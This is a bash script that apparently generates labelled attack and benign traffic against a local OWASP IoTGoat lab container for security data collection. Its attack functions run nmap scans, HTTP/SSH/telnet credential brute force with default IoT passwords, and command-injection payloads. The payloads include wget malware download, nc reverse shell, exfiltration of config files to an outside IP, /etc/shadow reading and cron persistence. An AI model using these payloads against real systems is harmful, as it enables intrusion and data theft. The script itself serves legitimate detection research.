#!/bin/bash
# =============================================================================
# 02_inject_scenarios.sh
# Run these in a SEPARATE terminal while 01_master_collector.sh is running.
# Each function runs continuously for the duration of the collection session.
# =============================================================================

source config.env 2>/dev/null || true
IOTGOAT_URL="http://localhost:8080"
IOTGOAT_IP="${CONTAINER_IP:-172.17.0.2}"

# ── Helper: print what's happening ───────────────────────────────────────────
log() { echo "[$(date +%H:%M:%S)] $1"; }

# =============================================================================
# SCENARIO: NORMAL
# Light, realistic web browsing — 1-2 requests per minute
# Run for full 10 minutes (600s)
# =============================================================================
inject_normal() {
    log "Starting NORMAL traffic injection (light browsing)"
    # IoTGoat pages to visit — realistic user browsing LuCI interface
    PAGES=(
        "/"
        "/cgi-bin/luci"
        "/cgi-bin/luci/admin/status/overview"
        "/cgi-bin/luci/admin/network/network"
        "/cgi-bin/luci/admin/system/system"
    )

    DURATION=600
    for ((i=0; i<DURATION; i+=30)); do
        PAGE="${PAGES[$((RANDOM % ${#PAGES[@]}))]}"
        curl -s -o /dev/null --max-time 5 \
            -u "root:iotgoatv0.1" \
            "${IOTGOAT_URL}${PAGE}" && log "GET ${PAGE}" || log "GET ${PAGE} (no response)"
        sleep $((25 + RANDOM % 10))
    done
    log "Normal injection complete"
}

# =============================================================================
# SCENARIO: ATTACK — PORT SCAN + SERVICE FINGERPRINT
# Simulates Mirai-like reconnaissance phase
# Run for full 10 minutes with repeated scan waves
# =============================================================================
inject_attack_scan() {
    log "Starting ATTACK: Port scan + service fingerprint"

    # Check nmap
    if ! command -v nmap &>/dev/null; then
        log "ERROR: nmap not found. Install: sudo apt install nmap"
        exit 1
    fi

    DURATION=600
    ELAPSED=0

    while (( ELAPSED < DURATION )); do
        # Wave 1: Fast SYN scan — all common ports (Mirai-style)
        log "nmap SYN scan (wave)"
        nmap -sS -T4 --open -p 22,23,80,443,8080,8443,2323,7547,9527 \
             "$IOTGOAT_IP" -oX /dev/null 2>/dev/null
        sleep 5

        # Wave 2: Service version fingerprint
        log "nmap service version scan"
        nmap -sV -T3 -p 22,23,80,8080 "$IOTGOAT_IP" -oX /dev/null 2>/dev/null
        sleep 10

        # Wave 3: Script-based vulnerability scan
        log "nmap vuln scripts"
        nmap --script=http-vuln-cve2011-3192,http-auth-finder \
             -p 80,8080 "$IOTGOAT_IP" -oX /dev/null 2>/dev/null || true
        sleep 15

        # Wave 4: Aggressive all-port scan
        log "nmap full port scan"
        nmap -sS -T4 -p- --min-rate 1000 \
             "$IOTGOAT_IP" -oX /dev/null 2>/dev/null
        sleep 20

        ELAPSED=$(( ELAPSED + 50 ))
        log "Elapsed: ${ELAPSED}s / ${DURATION}s"
    done

    log "Attack scan injection complete"
}

# =============================================================================
# SCENARIO: ATTACK — BRUTE FORCE (SSH + HTTP)
# Simulates credential stuffing — IoTGoat is deliberately vulnerable
# =============================================================================
inject_attack_bruteforce() {
    log "Starting ATTACK: Brute force (SSH + HTTP)"

    DURATION=600
    ELAPSED=0

    # Common IoT default credential list
    USERS=("root" "admin" "user" "guest" "support" "operator")
    PASSES=("" "admin" "password" "1234" "12345" "iotgoat" "root" "toor" \
            "7ujMko0vizxv" "openssl" "default" "ubnt" "pass" "alpine")

    while (( ELAPSED < DURATION )); do

        # HTTP brute force against LuCI login
        log "HTTP brute force (LuCI login)"
        for user in "${USERS[@]}"; do
            for pass in "${PASSES[@]}"; do
                curl -s -o /dev/null --max-time 3 \
                    -X POST "${IOTGOAT_URL}/cgi-bin/luci" \
                    --data "luci_username=${user}&luci_password=${pass}" &
                sleep 0.1
            done
        done
        wait
        sleep 5

        # SSH brute force using hydra (if available)
        if command -v hydra &>/dev/null; then
            log "Hydra SSH brute force"
            # Create temp wordlist
            printf '%s\n' "${PASSES[@]}" > /tmp/passlist.txt
            printf '%s\n' "${USERS[@]}"  > /tmp/userlist.txt
            hydra -L /tmp/userlist.txt -P /tmp/passlist.txt \
                  -t 4 -f -q \
                  "ssh://${IOTGOAT_IP}:${SSH_PORT}" \
                  2>/dev/null || true
        else
            # Manual SSH attempt loop
            log "Manual SSH attempts (hydra not found)"
            for user in "${USERS[@]}"; do
                for pass in "${PASSES[@]}"; do
                    sshpass -p "$pass" ssh \
                        -o ConnectTimeout=2 \
                        -o StrictHostKeyChecking=no \
                        -o BatchMode=yes \
                        -p "$SSH_PORT" \
                        "${user}@localhost" \
                        "id" 2>/dev/null &
                done
            done
            wait
        fi
        sleep 10

        # Telnet brute force (IoTGoat often has telnet)
        log "Telnet connection attempts"
        for pass in "${PASSES[@]}"; do
            timeout 3 bash -c "echo -e 'root\n${pass}\nexit\n' | \
                telnet localhost 2323" 2>/dev/null &
        done
        wait
        sleep 5

        ELAPSED=$(( ELAPSED + 50 ))
        log "Elapsed: ${ELAPSED}s / ${DURATION}s"
    done

    log "Brute force injection complete"
}

# =============================================================================
# SCENARIO: ATTACK — COMMAND INJECTION
# Exploits IoTGoat's known web vulnerabilities (OWASP IoTGoat deliberately
# has command injection in its web interface)
# =============================================================================
inject_attack_cmdi() {
    log "Starting ATTACK: Command injection exploitation"

    DURATION=600
    ELAPSED=0

    # First: authenticate
    log "Authenticating to IoTGoat..."
    SESSION=$(curl -s -c /tmp/iotgoat_cookie.txt \
        -X POST "${IOTGOAT_URL}/cgi-bin/luci" \
        --data "luci_username=root&luci_password=iotgoatv0.1" \
        -D - 2>/dev/null | grep -i "set-cookie" | head -1 || true)

    # IoTGoat known vulnerable endpoints — command injection payloads
    CMDI_PAYLOADS=(
        # Basic command injection
        '127.0.0.1; id'
        '127.0.0.1 && cat /etc/passwd'
        '127.0.0.1 | uname -a'
        '127.0.0.1; wget http://192.168.1.100/malware -O /tmp/m'
        '127.0.0.1; chmod 777 /tmp/m && /tmp/m'
        # Reverse shell attempts
        '127.0.0.1; nc -e /bin/sh 192.168.1.100 4444'
        '127.0.0.1; /bin/busybox telnetd -l /bin/sh -p 31337'
        # Exfiltration simulation
        '127.0.0.1; cat /etc/config/wireless | nc 192.168.1.100 5555'
        '127.0.0.1; cat /etc/shadow | base64'
        # Persistence
        '127.0.0.1; echo "*/1 * * * * /tmp/m" >> /etc/crontabs/root'
    )

    while (( ELAPSED < DURATION )); do
        # Vulnerable endpoint: ping/traceroute functions in IoTGoat
        for payload in "${CMDI_PAYLOADS[@]}"; do
            log "CMDI payload: ${payload:0:40}..."
            curl -s -o /dev/null --max-time 5 \
                -b /tmp/iotgoat_cookie.txt \
                -X POST "${IOTGOAT_URL}/cgi-bin/luci/admin/network/diagnostics/ping" \
                --data "count=1&ipaddr=$(python3 -c "import urllib.parse; print(urllib.parse.quote('${payload}'))")" \
                2>/dev/null || true

            # Also try direct parameter injection
            curl -s -o /dev/null --max-time 5 \
                -b /tmp/iotgoat_cookie.txt \
                "${IOTGOAT_URL}/cgi-bin/luci/admin/network/diagnostics?cmd=${payload}" \
                2>/dev/null || true

            sleep 2
        done

        # XSS + CSRF payloads (creates different network patterns)
        curl -s -o /dev/null --max-time 3 \
            "${IOTGOAT_URL}/cgi-bin/luci/admin?q=<script>alert(1)</script>" 2>/dev/null || true

        sleep 10
        ELAPSED=$(( ELAPSED + 30 ))
        log "Elapsed: ${ELAPSED}s / ${DURATION}s"
    done

    log "Command injection injection complete"
}

# =============================================================================
# SCENARIO: HIGH LOAD
# Legitimate but heavy traffic — stress tests the web server
# Creates high CPU/network usage without malicious behavior
# =============================================================================
inject_highload() {
    log "Starting HIGH LOAD traffic injection"

    if ! command -v ab &>/dev/null && ! command -v wrk &>/dev/null; then
        log "Neither 'ab' nor 'wrk' found. Installing ab..."
        sudo apt install -y apache2-utils 2>/dev/null || true
    fi

    DURATION=600
    ELAPSED=0

    while (( ELAPSED < DURATION )); do

        if command -v ab &>/dev/null; then
            log "ab: 500 requests, 20 concurrent"
            ab -n 500 -c 20 -q \
               -A "root:iotgoatv0.1" \
               "${IOTGOAT_URL}/cgi-bin/luci/" 2>/dev/null || true
        elif command -v wrk &>/dev/null; then
            log "wrk: 20s at 50 concurrent"
            wrk -t4 -c50 -d20s "${IOTGOAT_URL}/" 2>/dev/null || true
        else
            # Fallback: curl loop
            log "curl loop (fallback)"
            for i in $(seq 1 50); do
                curl -s -o /dev/null --max-time 2 "${IOTGOAT_URL}/" &
            done
            wait
        fi

        sleep 5
        ELAPSED=$(( ELAPSED + 30 ))
        log "Elapsed: ${ELAPSED}s / ${DURATION}s"
    done

    log "High load injection complete"
}

# =============================================================================
# Entry point
# =============================================================================
case "${1:-help}" in
    normal)            inject_normal ;;
    attack_scan)       inject_attack_scan ;;
    attack_bruteforce) inject_attack_bruteforce ;;
    attack_cmdi)       inject_attack_cmdi ;;
    highload)          inject_highload ;;
    help|*)
        echo "Usage: bash 02_inject_scenarios.sh <scenario>"
        echo ""
        echo "Scenarios:"
        echo "  normal            — light web browsing (baseline)"
        echo "  attack_scan       — nmap port scan + service fingerprint"
        echo "  attack_bruteforce — hydra/manual SSH+HTTP credential brute force"
        echo "  attack_cmdi       — command injection via vulnerable web endpoints"
        echo "  highload          — legitimate heavy HTTP traffic (ab/wrk)"
        echo ""
        echo "Run in a SEPARATE terminal while 01_master_collector.sh is active."
        ;;
esac
